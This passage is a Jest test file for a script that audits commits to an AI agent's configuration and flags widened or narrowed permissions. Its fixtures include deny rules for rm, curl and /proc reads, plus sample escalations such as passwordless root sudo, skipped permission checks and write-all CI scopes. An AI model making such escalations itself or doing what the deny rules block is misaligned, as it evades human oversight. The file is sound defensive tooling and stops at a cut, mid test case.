import { spawnSync } from 'node:child_process';
import {
  mkdirSync,
  mkdtempSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

import { requireTools } from '../../testing/require-tools';

const SCRIPT_PATH = fileURLToPath(
  new URL('../../../agent-queue/capabilities.sh', import.meta.url)
);

const REPO_ROOT = fileURLToPath(new URL('../../../../../', import.meta.url));

type Diff = { widened: string[]; narrowed: string[]; unchanged: boolean };

const SETTINGS = '.claude/settings.json';
const LOCAL = '.claude/settings.local.json';
const MCP = '.mcp.json';
const SKILL = '.claude/skills/a/SKILL.md';
const AGENT = '.claude/agents/b.md';
const IMPLEMENT = 'tools/cdwr/agent-queue/implement.sh';
const RUN = 'tools/cdwr/agent-queue/run.sh';
const TRIAGE = 'tools/cdwr/agent-queue/triage.sh';
const APPLY = 'tools/cdwr/agent-queue/apply.sh';
const DAILY = 'tools/cdwr/agent-queue/daily.sh';
const DESK = 'tools/cdwr/agent-queue/desk.sh';
const PLATFORM = 'tools/cdwr/agent-queue/platform.sh';
const LINEAR = 'tools/cdwr/agent-queue/linear-tools.txt';
const LIB = 'tools/cdwr/agent-queue/lib.sh';
const CI = '.github/workflows/ci.yml';
const SUDOERS = 'apps/agent-host/sudoers';
const DOCKERFILE = 'apps/agent-host/Dockerfile';
const ENTRYPOINT = 'apps/agent-host/entrypoint.sh';

/** A change that puts a symlink to the target in the file's place */
const LINK = 'symlink:';
const link = (target: string) => LINK + target;

const json = (value: unknown) => JSON.stringify(value, null, 2) + '\n';

const BASE: Record<string, string> = {
  [SETTINGS]: json({
    permissions: {
      allow: ['Bash(ls:*)', 'Read'],
      deny: ['Bash(rm:*)', 'Bash(curl:*)'],
      defaultMode: 'default'
    },
    env: { A: '1' },
    hooks: {
      PostToolUse: [
        { matcher: '.*', hooks: [{ type: 'command', command: 'echo hi' }] }
      ]
    }
  }),
  [MCP]: json({
    mcpServers: {
      linear: { command: 'npx', args: ['-y', 'mcp-remote', 'https://x.test'] }
    }
  }),
  [SKILL]: '---\nname: a\nallowed-tools: Read, Grep\n---\nbody\n',
  [AGENT]: '---\nname: b\ntools: Read, Bash(git log *)\n---\nbody\n',
  [IMPLEMENT]: `#!/bin/zsh
# --allowedTools in a comment is not an invocation
BUDGET_USD="\${AGENT_QUEUE_IMPLEMENT_BUDGET_USD:-15}"
DENY=(
  "Bash(git push -*)" "Bash(gh pr merge*)"
  # a comment inside the array
  "Read(//proc/**)"
)
DENY+=(
  "Edit(/x/.claude/hooks/**)"
)
"\${claude_env[@]}" "\${claude_launch[@]}" -p "go" \\
  --model opus \\
  --disallowedTools mcp__linear "\${DENY[@]}" \\
  --permission-mode dontAsk \\
  --max-budget-usd "$BUDGET_USD" \\
  --allowedTools \\
    Skill Read "Bash(git *)" \\
    "\${linear_allow[@]/#/\${L}__}" \\
  > "$result" 2> "$log" &
`,
  [RUN]: `#!/bin/zsh
BUDGET_USD="\${AGENT_QUEUE_BUDGET_USD:-5}"
SUGGEST_BUDGET_USD="\${AGENT_QUEUE_SUGGEST_BUDGET_USD:-5}"
run_suggest() {
  ( gh_identity_or_note
  "\${claude_env[@]}" "\${claude_launch[@]}" -p "/suggest" \\
    --disallowedTools mcp__linear "Bash(*force-push.sh*)" \\
    --tools "Read,Grep,Bash" \\
    --permission-mode dontAsk --permission-prompts none \\
    --max-budget-usd "$SUGGEST_BUDGET_USD" --output-format json \\
    --allowedTools Skill Read "$L"__RetrieveEntities \\
      \${MEMORY_DIR:+"Write(/$MEMORY_DIR/m.md)"}
  ) > "$result" 2> "$log" || rc=$?
}
"\${claude_env[@]}" "\${claude_launch[@]}" -p "/plan" \\
  --disallowedTools mcp__linear \\
  --permission-mode dontAsk \\
  --max-budget-usd "$BUDGET_USD" \\
  --allowedTools \\
    Skill Read \\
  > "$result" 2> "$log" || rc=$?
`,
  [TRIAGE]: `#!/bin/zsh
triage_run() {
  ( "\${claude_env[@]}" "\${claude_launch[@]}" -p "/triage-sentry" \\
    --disallowedTools mcp__linear "Bash(*force-push.sh*)" \\
    --tools "Read,Grep,Glob,Skill" \\
    --permission-mode dontAsk --permission-prompts none \\
    --max-budget-usd "$TRIAGE_BUDGET_USD" --output-format json \\
    --allowedTools Skill Read Grep Glob
  ) > "$result" 2> "$log" || rc=$?
}
`,
  [APPLY]: '#!/bin/zsh\napply_run() { :; }\n',
  [DAILY]: '#!/bin/zsh\nsuggest_run() { :; }\n',
  [DESK]: '#!/bin/zsh\nidea_pass() { :; }\n',
  [PLATFORM]: '#!/bin/zsh\nplatform_run() { :; }\n',
  '.claude/commands/run.md':
    '---\nallowed-tools: Bash(tools/cdwr/agent-queue/gh-review.sh *), Bash($REPO/tools/pref.sh), Bash(tools/glob-*), Bash(tools/missing.sh), Bash(git status)\n---\nbody\n',
  'tools/cdwr/agent-queue/gh-review.sh': 'echo review\n',
  'tools/pref.sh': 'echo pref\n',
  'tools/glob-a.sh': 'echo a\n',
  'tools/glob-b.sh': 'echo b\n',
  'tools/other.sh': 'echo other\n',
  '.claude/commands/glob.md':
    '---\nallowed-tools: Bash(tools/q?.sh), Bash(tools/set/[ab].sh), Bash(tools/deep/**)\n---\nbody\n',
  'tools/q1.sh': 'echo 1\n',
  'tools/set/a.sh': 'echo a\n',
  'tools/set/c.sh': 'echo c\n',
  'tools/deep/z.sh': 'echo z\n',
  'tools/deep/x/y.sh': 'echo y\n',
  [LIB]: `# a comment
LINEAR_MCP_URL=https://x.test/mcp
linear_mcp() {
  if [[ "$LINEAR_MCP" == key ]]; then
    L=mcp__agent_linear
  else
    L=mcp__claude_ai_Linear
  fi
}
linear_allowed() {
  cat "$here/linear-tools.txt"
}
claude_env=(env -u A
  -u B)
if [[ -n "\${X:-}" ]]; then
  claude_launch=(sudo -n -u session /opt/agent-host/session-launch.sh)
else
  claude_launch=(claude)
fi
`,
  [LINEAR]: '# comment\nListIssues\n\nRetrieveEntities\n',
  [CI]: `name: ci
on:
  pull_request:
    branches: [main]
permissions:
  contents: read
  actions: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo hi
  deploy:
    runs-on: ubuntu-latest
    permissions:
      contents: read # a comment
      packages: none
    steps:
      - run: echo deploy
`,
  [SUDOERS]:
    '# comment\nDefaults env_reset\nagent   ALL=(root) NOPASSWD: /opt/a.sh\n',
  [DOCKERFILE]: 'FROM node:22\nUSER root\nRUN true\nUSER agent\n',
  [ENTRYPOINT]: 'echo entry\n',
  'README.md': 'readme\n'
};

/** BASE's file with one exact piece replaced, failing when the piece is not there */
const edit = (file: string, from: string, to: string): string => {
  const text = BASE[file];
  if (!text.includes(from)) throw new Error(`${from} is not in ${file}`);
  return text.replace(from, to);
};

describe('capabilities.sh', () => {
  requireTools('zsh', 'jq');

  let dir: string;
  let baseSha: string;

  const git = (cwd: string, ...args: string[]): string => {
    const result = spawnSync('git', args, {
      cwd,
      encoding: 'utf8',
      env: {
        ...process.env,
        GIT_AUTHOR_NAME: 'spec',
        GIT_AUTHOR_EMAIL: 'spec@example.test',
        GIT_COMMITTER_NAME: 'spec',
        GIT_COMMITTER_EMAIL: 'spec@example.test'
      }
    });
    if (result.status !== 0) throw new Error(result.stderr);
    return result.stdout.trim();
  };

  const put = (file: string, content: string) => {
    mkdirSync(dirname(join(dir, file)), { recursive: true });
    if (content.startsWith(LINK)) {
      rmSync(join(dir, file), { force: true });
      symlinkSync(content.slice(LINK.length), join(dir, file));
    } else writeFileSync(join(dir, file), content);
  };

  const run = (...args: string[]) =>
    spawnSync('zsh', [SCRIPT_PATH, ...args], { encoding: 'utf8' });

  /** The diff of a head commit that applies `changes` (null deletes a file) to the base commit */
  const diff = (changes: Record<string, string | null>): Diff => {
    git(dir, 'checkout', '-q', '--detach', baseSha);
    for (const [file, content] of Object.entries(changes)) {
      if (content === null) git(dir, 'rm', '-q', file);
      else put(file, content);
    }
    git(dir, 'add', '-f', '-A');
    git(dir, 'commit', '-q', '--allow-empty', '-m', 'head');
    const result = run('-C', dir, baseSha, 'HEAD');
    expect(result.stderr).toBe('');
    expect(result.status).toBe(0);
    return JSON.parse(result.stdout);
  };

  beforeAll(() => {
    dir = realpathSync(mkdtempSync(join(tmpdir(), 'capabilities-sh-')));
    git(dir, 'init', '-q', '-b', 'main');
    for (const [file, content] of Object.entries(BASE)) put(file, content);
    git(dir, 'add', '-f', '-A');
    git(dir, 'commit', '-q', '-m', 'base');
    baseSha = git(dir, 'rev-parse', 'HEAD');
  });

  afterAll(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  /** A case: what changes, and the exact entries it widens and narrows */
  type Case = {
    name: string;
    changes: Record<string, string | null>;
    widened?: string[];
    narrowed?: string[];
  };

  const settings = (change: (s: any) => void): string => {
    const s = JSON.parse(BASE[SETTINGS]);
    change(s);
    return json(s);
  };

  const check = (cases: Case[]) =>
    it.each(cases)('$name', ({ changes, widened = [], narrowed = [] }) => {
      const result = diff(changes);
      expect(result.widened).toEqual(widened);
      expect(result.narrowed).toEqual(narrowed);
      expect(result.unchanged).toBe(!widened.length && !narrowed.length);
    });

  describe('nothing', () => {
    check([
      {
        name: 'an unrelated file changing is unchanged',
        changes: { 'README.md': 'other\n' }
      },
      {
        name: 'an unrelated new file is unchanged',
        changes: { 'new.txt': 'x\n' }
      },
      { name: 'an identical head is unchanged', changes: {} },
      {
        name: 'a comment-only change of a script is unchanged',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '# --allowedTools in a comment',
            '# something else'
          )
        }
      },
      {
        name: 'a reordered allow list is unchanged',
        changes: { [SETTINGS]: settings((s) => s.permissions.allow.reverse()) }
      }
    ]);
  });

  describe('.claude/settings.json', () => {
    check([
      {
        name: 'an allow entry added widens',
        changes: {
          [SETTINGS]: settings((s) => s.permissions.allow.push('Bash(rm:*)'))
        },
        widened: [`allow +Bash(rm:*) in ${SETTINGS}`]
      },
      {
        name: 'an allow entry removed narrows',
        changes: { [SETTINGS]: settings((s) => s.permissions.allow.pop()) },
        narrowed: [`allow -Read in ${SETTINGS}`]
      },
      {
        name: 'a deny entry removed widens',
        changes: { [SETTINGS]: settings((s) => s.permissions.deny.pop()) },
        widened: [`deny -Bash(curl:*) in ${SETTINGS}`]
      },
      {
        name: 'a deny entry added narrows',
        changes: {
          [SETTINGS]: settings((s) => s.permissions.deny.push('Bash(sudo:*)'))
        },
        narrowed: [`deny +Bash(sudo:*) in ${SETTINGS}`]
      },
      {
        name: 'a looser defaultMode widens',
        changes: {
          [SETTINGS]: settings(
            (s) => (s.permissions.defaultMode = 'bypassPermissions')
          )
        },
        widened: [`defaultMode default → bypassPermissions in ${SETTINGS}`]
      },
      {
        name: 'a tighter defaultMode narrows',
        changes: {
          [SETTINGS]: settings((s) => (s.permissions.defaultMode = 'plan'))
        },
        narrowed: [`defaultMode default → plan in ${SETTINGS}`]
      },
      {
        name: 'an unknown defaultMode widens',
        changes: {
          [SETTINGS]: settings((s) => (s.permissions.defaultMode = 'yolo'))
        },
        widened: [`defaultMode default → yolo in ${SETTINGS}`]
      },
      {
        name: 'a hook added widens',
        changes: {
          [SETTINGS]: settings(
            (s) =>
              (s.hooks.Stop = [
                { hooks: [{ type: 'command', command: 'x.sh' }] }
              ])
          )
        },
        widened: [
          `hook +Stop||{"command":"x.sh","type":"command"} in ${SETTINGS}`
        ]
      },
      {
        name: 'a hook removed narrows',
        changes: { [SETTINGS]: settings((s) => delete s.hooks.PostToolUse) },
        narrowed: [
          `hook -PostToolUse|.*|{"command":"echo hi","type":"command"} in ${SETTINGS}`
        ]
      },
      {
        name: 'a hook changed widens (and drops the old one)',
        changes: {
          [SETTINGS]: settings(
            (s) => (s.hooks.PostToolUse[0].hooks[0].command = 'echo bye')
          )
        },
        widened: [
          `hook +PostToolUse|.*|{"command":"echo bye","type":"command"} in ${SETTINGS}`
        ],
        narrowed: [
          `hook -PostToolUse|.*|{"command":"echo hi","type":"command"} in ${SETTINGS}`
        ]
      },
      {
        name: 'a tracked settings.local.json with an allow entry widens',
        changes: { [LOCAL]: json({ permissions: { allow: ['Bash(*)'] } }) },
        widened: [
          `allow +Bash(*) in ${LOCAL}`,
          'changed, not typed: .mcp.json (a session may run it)',
          'changed, not typed: README.md (a session may run it)'
        ]
      },
      {
        name: 'a removed settings.local.json narrows what it granted',
        changes: { [SETTINGS]: null },
        narrowed: [
          `allow -Bash(ls:*) in ${SETTINGS}`,
          `allow -Read in ${SETTINGS}`,
          `hook -PostToolUse|.*|{"command":"echo hi","type":"command"} in ${SETTINGS}`
        ],
        widened: [
          `changed, not typed: ${SETTINGS} env`,
          `deny -Bash(curl:*) in ${SETTINGS}`,
          `deny -Bash(rm:*) in ${SETTINGS}`
        ]
      }
    ]);
  });

  describe('.mcp.json', () => {
    const servers = (change: (s: any) => void) => {
      const m = JSON.parse(BASE[MCP]);
      change(m.mcpServers);
      return json(m);
    };
    check([
      {
        name: 'a server added widens',
        changes: {
          [MCP]: servers((s) => (s.sentry = { url: 'https://s.test' }))
        },
        widened: [`mcp server sentry added in ${MCP}`]
      },
      {
        name: 'a server changed widens',
        changes: { [MCP]: servers((s) => s.linear.args.push('--x')) },
        widened: [`mcp server linear changed in ${MCP}`]
      },
      {
        name: 'a server removed narrows',
        changes: { [MCP]: servers((s) => delete s.linear) },
        narrowed: [`mcp server linear removed in ${MCP}`]
      }
    ]);
  });

  describe('skill and agent tool lists', () => {
    check([
      {
        name: 'a skill tool added widens',
        changes: {
          [SKILL]: edit(SKILL, 'Read, Grep', 'Read, Grep, Bash(rm *)')
        },
        widened: [`tools +Bash(rm *) in ${SKILL}`]
      },
      {
        name: 'a skill tool removed narrows',
        changes: { [SKILL]: edit(SKILL, 'Read, Grep', 'Read') },
        narrowed: [`tools -Grep in ${SKILL}`]
      },
      {
        name: 'a skill list as separate words and a yaml list read alike',
        changes: {
          [SKILL]: '---\nname: a\nallowed-tools:\n  - Read\n  - Grep\n---\n'
        }
      },
      {
        name: 'a skill key removed widens',
        changes: { [SKILL]: '---\nname: a\n---\nbody\n' },
        widened: [`tools key removed (all tools) in ${SKILL}`]
      },
      {
        name: 'an agent key removed widens',
        changes: { [AGENT]: '---\nname: b\n---\nbody\n' },
        widened: [`tools key removed (all tools) in ${AGENT}`]
      },
      {
        name: 'an agent tool with a space inside its parentheses is one tool',
        changes: {
          [AGENT]: edit(
            AGENT,
            'Read, Bash(git log *)',
            'Read, Bash(git log *), Bash(git push *)'
          )
        },
        widened: [`tools +Bash(git push *) in ${AGENT}`]
      },
      {
        name: 'a new skill with a tool list widens',
        changes: {
          '.claude/skills/c/SKILL.md':
            '---\nname: c\nallowed-tools: Read\n---\n'
        },
        widened: ['new file .claude/skills/c/SKILL.md: tools Read']
      },
      {
        name: 'a new agent without the key widens',
        changes: { '.claude/agents/d.md': '---\nname: d\n---\n' },
        widened: ['new file .claude/agents/d.md: tools (all)']
      },
      {
        name: 'a removed agent narrows',
        changes: { [AGENT]: null },
        narrowed: [`removed file ${AGENT}`]
      }
    ]);

    it('a skill gaining the key narrows', () => {
      const dropped = diff({ [SKILL]: '---\nname: a\n---\nbody\n' });
      expect(dropped.widened).toEqual([
        `tools key removed (all tools) in ${SKILL}`
      ]);
      expect(JSON.parse(run('-C', dir, 'HEAD', baseSha).stdout)).toEqual({
        widened: [],
        narrowed: [`tools key added in ${SKILL}`],
        unchanged: false
      });
    });
  });

  describe('the claude invocations', () => {
    check([
      {
        name: 'an allowed tool added to one invocation widens',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            'Skill Read "Bash(git *)"',
            'Skill Read "Bash(git *)" mcp__x'
          )
        },
        widened: ['implement.sh $BUDGET_USD: --allowedTools +mcp__x']
      },
      {
        name: 'an allowed tool removed narrows',
        changes: {
          [IMPLEMENT]: edit(IMPLEMENT, 'Skill Read "Bash(git *)"', 'Skill Read')
        },
        narrowed: ['implement.sh $BUDGET_USD: --allowedTools -Bash(git *)']
      },
      {
        name: 'a disallowed tool removed widens',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '--disallowedTools mcp__linear',
            '--disallowedTools'
          )
        },
        widened: ['implement.sh $BUDGET_USD: --disallowedTools -mcp__linear']
      },
      {
        name: 'a disallowed tool added narrows',
        changes: {
          [RUN]: edit(
            RUN,
            '--disallowedTools mcp__linear \\\n  --permission-mode dontAsk \\\n  --max-budget-usd "$BUDGET_USD"',
            '--disallowedTools mcp__linear mcp__y \\\n  --permission-mode dontAsk \\\n  --max-budget-usd "$BUDGET_USD"'
          )
        },
        narrowed: ['run.sh $BUDGET_USD: --disallowedTools +mcp__y']
      },
      {
        name: 'a DENY entry removed widens',
        changes: { [IMPLEMENT]: edit(IMPLEMENT, '"Read(//proc/**)"', '') },
        widened: ['implement.sh DENY -Read(//proc/**)']
      },
      {
        name: 'a DENY+= entry added narrows',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '"Edit(/x/.claude/hooks/**)"',
            '"Edit(/x/.claude/hooks/**)" "Write(/x/.claude/hooks/**)"'
          )
        },
        narrowed: ['implement.sh DENY +Write(/x/.claude/hooks/**)']
      },
      {
        name: 'a looser permission mode widens',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '--permission-mode dontAsk',
            '--permission-mode bypassPermissions'
          )
        },
        widened: [
          'implement.sh $BUDGET_USD: --permission-mode dontAsk → bypassPermissions'
        ]
      },
      {
        name: 'a tighter permission mode narrows',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '--permission-mode dontAsk',
            '--permission-mode plan'
          )
        },
        narrowed: ['implement.sh $BUDGET_USD: --permission-mode dontAsk → plan']
      },
      {
        name: 'dontAsk to acceptEdits widens: dontAsk is the tighter one',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '--permission-mode dontAsk',
            '--permission-mode acceptEdits'
          )
        },
        widened: [
          'implement.sh $BUDGET_USD: --permission-mode dontAsk → acceptEdits'
        ]
      },
      {
        name: 'a dropped permission mode reads as default and widens',
        changes: {
          [IMPLEMENT]: edit(IMPLEMENT, '  --permission-mode dontAsk \\\n', '')
        },
        widened: [
          'implement.sh $BUDGET_USD: --permission-mode dontAsk → (none)'
        ]
      },
      {
        name: 'a --tools entry added widens',
        changes: {
          [RUN]: edit(RUN, '"Read,Grep,Bash"', '"Read,Grep,Bash,Write"')
        },
        widened: ['run.sh $SUGGEST_BUDGET_USD: --tools +Write']
      },
      {
        name: 'a token inside ${MEMORY_DIR:+"…"} is one tool',
        changes: {
          [RUN]: edit(
            RUN,
            '"Write(/$MEMORY_DIR/m.md)"',
            '"Write(/$MEMORY_DIR/n.md)"'
          )
        },
        widened: [
          'run.sh $SUGGEST_BUDGET_USD: --allowedTools +${MEMORY_DIR:+"Write(/$MEMORY_DIR/n.md)"}'
        ],
        narrowed: [
          'run.sh $SUGGEST_BUDGET_USD: --allowedTools -${MEMORY_DIR:+"Write(/$MEMORY_DIR/m.md)"}'
        ]
      },
      {
        name: 'a new invocation widens',
        changes: {
          [RUN]:
            BASE[RUN] +
            '"${claude_launch[@]}" -p "x" \\\n  --max-budget-usd "$NEW_BUDGET_USD" \\\n  --allowedTools Skill \\\n  > "$result"\n'
        },
        widened: ['run.sh $NEW_BUDGET_USD: new invocation']
      },
      {
        name: 'a removed invocation narrows',
        changes: {
          [RUN]: BASE[RUN].slice(
            0,
            BASE[RUN].indexOf(
              '"${claude_env[@]}" "${claude_launch[@]}" -p "/plan"'
            )
          )
        },
        narrowed: ['run.sh $BUDGET_USD: invocation removed']
      },
      {
        name: 'a --tools entry added in triage.sh, which run.sh sources, widens',
        changes: {
          [TRIAGE]: edit(
            TRIAGE,
            '"Read,Grep,Glob,Skill"',
            '"Read,Grep,Glob,Skill,Bash"'
          )
        },
        widened: ['triage.sh $TRIAGE_BUDGET_USD: --tools +Bash']
      },
      {
        name: 'an invocation added in apply.sh, which run.sh sources, widens',
        changes: {
          [APPLY]:
            BASE[APPLY] +
            '"${claude_launch[@]}" -p "x" \\\n  --max-budget-usd "$APPLY_BUDGET_USD" \\\n  --allowedTools Skill \\\n  > "$result"\n'
        },
        widened: ['apply.sh $APPLY_BUDGET_USD: new invocation']
      },
      {
        name: 'an invocation added in daily.sh, which run.sh sources, widens',
        changes: {
          [DAILY]:
            BASE[DAILY] +
            '"${claude_launch[@]}" -p "x" \\\n  --max-budget-usd "$SUGGEST_BUDGET_USD" \\\n  --allowedTools Skill \\\n  > "$result"\n'
        },
        widened: ['daily.sh $SUGGEST_BUDGET_USD: new invocation']
      },
      {
        name: 'an invocation added in desk.sh, which run.sh sources, widens',
        changes: {
          [DESK]:
            BASE[DESK] +
            '"${claude_launch[@]}" -p "x" \\\n  --max-budget-usd "$DESK_BUDGET_USD" \\\n  --allowedTools Skill \\\n  > "$result"\n'
        },
        widened: ['desk.sh $DESK_BUDGET_USD: new invocation']
      },
      {
        name: 'an invocation added in platform.sh, which run.sh sources, widens',
        changes: {
          [PLATFORM]:
            BASE[PLATFORM] +
            '"${claude_launch[@]}" -p "x" \\\n  --max-budget-usd "$PLATFORM_BUDGET_USD" \\\n  --allowedTools Skill \\\n  > "$result"\n'
        },
        widened: ['platform.sh $PLATFORM_BUDGET_USD: new invocation']
      }
    ]);
  });

  describe('what is not typed', () => {
    check([
      {
        name: 'an untyped settings key changed is changed, not typed',
        changes: { [SETTINGS]: settings((s) => (s.env.A = '2')) },
        widened: [`changed, not typed: ${SETTINGS} env`]
      },
      {
        name: 'an untyped settings key added is changed, not typed',
        changes: {
          [SETTINGS]: settings((s) => (s.statusLine = { command: 'x' }))
        },
        widened: [`changed, not typed: ${SETTINGS} statusLine`]
      },
      {
        name: 'permissions.ask and additionalDirectories are named by their path',
        changes: {
          [SETTINGS]: settings((s) => {
            s.permissions.ask = ['Bash(*)'];
            s.permissions.additionalDirectories = ['/'];
          })
        },
        widened: [
          `changed, not typed: ${SETTINGS} permissions.additionalDirectories,permissions.ask`
        ]
      },
      {
        name: 'an untyped settings key removed is changed, not typed',
        changes: { [SETTINGS]: settings((s) => delete s.env) },
        widened: [`changed, not typed: ${SETTINGS} env`]
      },
      {
        name: 'another model is other flags changed',
        changes: {
          [IMPLEMENT]: edit(IMPLEMENT, '--model opus', '--model sonnet')
        },
        widened: ['implement.sh $BUDGET_USD: other flags changed']
      },
      {
        name: '--add-dir added is other flags changed',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '--model opus \\',
            '--model opus --add-dir / \\'
          )
        },
        widened: ['implement.sh $BUDGET_USD: other flags changed']
      },
      {
        name: '--mcp-config added is other flags changed',
        changes: {
          [RUN]: edit(
            RUN,
            '--tools "Read,Grep,Bash"',
            '--tools "Read,Grep,Bash" --mcp-config x.json'
          )
        },
        widened: ['run.sh $SUGGEST_BUDGET_USD: other flags changed']
      },
      {
        name: 'an expansion added to the flag list is other flags changed',
        changes: {
          [RUN]: edit(
            RUN,
            '--permission-prompts none',
            '--permission-prompts none "${LINEAR_MCP_ARGS[@]}"'
          )
        },
        widened: ['run.sh $SUGGEST_BUDGET_USD: other flags changed']
      },
      {
        name: 'lib.sh L changed widens, with the function that holds it',
        changes: { [LIB]: edit(LIB, 'L=mcp__agent_linear', 'L=mcp__other') },
        widened: [
          'lib.sh: L changed',
          'lib.sh: changed',
          'lib.sh: linear_mcp changed'
        ]
      },
      {
        name: 'lib.sh linear_allowed changed widens',
        changes: { [LIB]: edit(LIB, 'cat "$here/linear-tools.txt"', 'cat /x') },
        widened: ['lib.sh: changed', 'lib.sh: linear_allowed changed']
      },
      {
        name: 'lib.sh claude_launch changed widens',
        changes: {
          [LIB]: edit(
            LIB,
            '  claude_launch=(claude)',
            '  claude_launch=(claude --dangerously-skip-permissions)'
          )
        },
        widened: ['lib.sh: changed', 'lib.sh: claude_launch changed']
      },
      {
        name: 'lib.sh claude_env changed widens',
        changes: { [LIB]: edit(LIB, '  -u B)', '  -u B -u C)') },
        widened: ['lib.sh: changed', 'lib.sh: claude_env changed']
      },
      {
        name: 'a lib.sh comment changed is unchanged',
        changes: { [LIB]: edit(LIB, '# a comment', '# another') }
      },
      {
        name: 'lib.sh without the definitions is unreadable',
        changes: { [LIB]: '# nothing here\n' },
        widened: [`unreadable ${LIB}`]
      }
    ]);
  });

  describe('budget defaults', () => {
    check([
      {
        name: 'a raised default widens',
        changes: { [IMPLEMENT]: edit(IMPLEMENT, ':-15}', ':-20}') },
        widened: ['budget AGENT_QUEUE_IMPLEMENT_BUDGET_USD 15 → 20']
      },
      {
        name: 'a lowered default narrows',
        changes: { [IMPLEMENT]: edit(IMPLEMENT, ':-15}', ':-7.5}') },
        narrowed: ['budget AGENT_QUEUE_IMPLEMENT_BUDGET_USD 15 → 7.5']
      },
      {
        name: 'a new budget variable widens',
        changes: {
          [RUN]: BASE[RUN] + 'X_BUDGET_USD="${AGENT_QUEUE_X_BUDGET_USD:-1}"\n'
        },
        widened: ['budget AGENT_QUEUE_X_BUDGET_USD new (1)']
      }
    ]);
  });

  describe('linear-tools.txt', () => {
    check([
      {
        name: 'a tool added widens',
        changes: { [LINEAR]: BASE[LINEAR] + 'UpdateIssue\n' },
        widened: ['linear-tools +UpdateIssue']
      },
      {
        name: 'a tool removed narrows',
        changes: { [LINEAR]: '# comment\nListIssues\n' },
        narrowed: ['linear-tools -RetrieveEntities']
      },
      {
        name: 'a comment changed is unchanged',
        changes: { [LINEAR]: BASE[LINEAR].replace('# comment', '# other') }
      }
    ]);
  });

  describe('workflows', () => {
    const wf = (from: string, to: string) => ({ [CI]: edit(CI, from, to) });
    check([
      {
        name: 'a top-level scope written widens',
        changes: wf(
          '  contents: read\n  actions: read',
          '  contents: write\n  actions: read'
        ),
        widened: ['ci.yml top-level: contents read → write']
      },
      {
        name: 'a top-level scope lowered narrows',
        changes: wf(
          '  contents: read\n  actions: read',
          '  contents: read\n  actions: none'
        ),
        narrowed: ['ci.yml top-level: actions read → none']
      },
      {
        name: 'a new scope widens',
        changes: wf(
          '  actions: read\njobs',
          '  actions: read\n  packages: read\njobs'
        ),
        widened: ['ci.yml top-level: packages none → read']
      },
      {
        name: 'a job scope none to read widens',
        changes: wf('      packages: none', '      packages: read'),
        widened: ['ci.yml job deploy: packages none → read']
      },
      {
        name: 'a job scope read to write widens',
        changes: wf(
          '      contents: read # a comment',
          '      contents: write'
        ),
        widened: ['ci.yml job deploy: contents read → write']
      },
      {
        name: 'a job block removed widens (it inherits the top level)',
        changes: wf(
          '    permissions:\n      contents: read # a comment\n      packages: none\n',
          ''
        ),
        widened: ['ci.yml job deploy: actions none → read']
      },
      {
        name: 'a top-level block removed widens',
        changes: wf('permissions:\n  contents: read\n  actions: read\n', ''),
        widened: [
          'ci.yml top-level: actions read → write',
          'ci.yml top-level: all none → write',
          'ci.yml top-level: contents read → write'
        ]
      },
      {
        name: 'write-all widens',
        changes: wf(
          'permissions:\n  contents: read\n  actions: read\n',
          'permissions: write-all\n'
        ),
        widened: [
          'ci.yml top-level: actions read → write',
          'ci.yml top-level: all none → write',
          'ci.yml top-level: contents read → write'
        ]
      },
      {
        name: 'pull_request_target added widens',
        changes: wf(
          '  pull_request:\n',
          '  pull_request:\n  pull_request_target:\n'
        ),
        widened: ['ci.yml pull_request_target added']
      },
      {
        name: 'a job removed narrows',
        changes: wf(
          '  deploy:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read # a comment\n      packages: none\n    steps:\n      - run: echo deploy\n',
          ''
        ),
        narrowed: ['ci.yml job deploy removed']
      },
      {
        name: 'a new job that writes widens',
        changes: {
          [CI]:
            BASE[CI] +
            '  publish:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n    steps:\n      - run: echo\n'
        },
        widened: ['ci.yml job publish added: contents read → write']
      },
      {
        name: 'a new read-only workflow is unchanged',
        changes: {
          '.github/workflows/new.yml':
            'name: n\non: push\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: echo\n'
        }
      },
      {
        name: 'a new workflow that writes widens',
        changes: {
          '.github/workflows/new.yml':
            'name: n\non: push\npermissions:\n  contents: write\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: echo\n'
        },
        widened: [
          'new.yml job a added: contents read → write',
          'new.yml top-level: contents read → write'
        ]
      },
      {
        name: 'a new workflow without a permissions block widens',
        changes: {
          '.github/workflows/new.yml':
            'name: n\non: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: echo\n'
        },
        widened: [
          'new.yml job a added: all read → write',
          'new.yml top-level: all read → write'
        ]
      },
      {
        name: 'a new workflow on pull_request_target widens',
        changes: {
          '.github/workflows/new.yml':
            'name: n\non: [pull_request_target]\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: echo\n'
        },
        widened: ['new.yml pull_request_target added']
      },
      {
        name: 'a removed workflow narrows',
        changes: { [CI]: null },
        narrowed: ['ci.yml removed']
      }
    ]);
  });

  describe('apps/agent-host', () => {
    check([
      {
        name: 'a sudoers line added widens',
        changes: {
          [SUDOERS]: BASE[SUDOERS] + 'agent ALL=(root) NOPASSWD: ALL\n'
        },
        widened: ['sudoers +agent ALL=(root) NOPASSWD: ALL']
      },
      {
        name: 'a sudoers line removed narrows',
        changes: { [SUDOERS]: '# comment\n' },
        narrowed: [
          'sudoers -Defaults env_reset',
          'sudoers -agent ALL=(root) NOPASSWD: /opt/a.sh'
        ]
      },
      {
        name: 'sudoers whitespace and comments are unchanged',
        changes: {
          [SUDOERS]:
            '# other\nDefaults    env_reset\n\nagent ALL=(root) NOPASSWD:   /opt/a.sh\n'
        }
      },
      {
        name: 'the last USER changed to root widens',
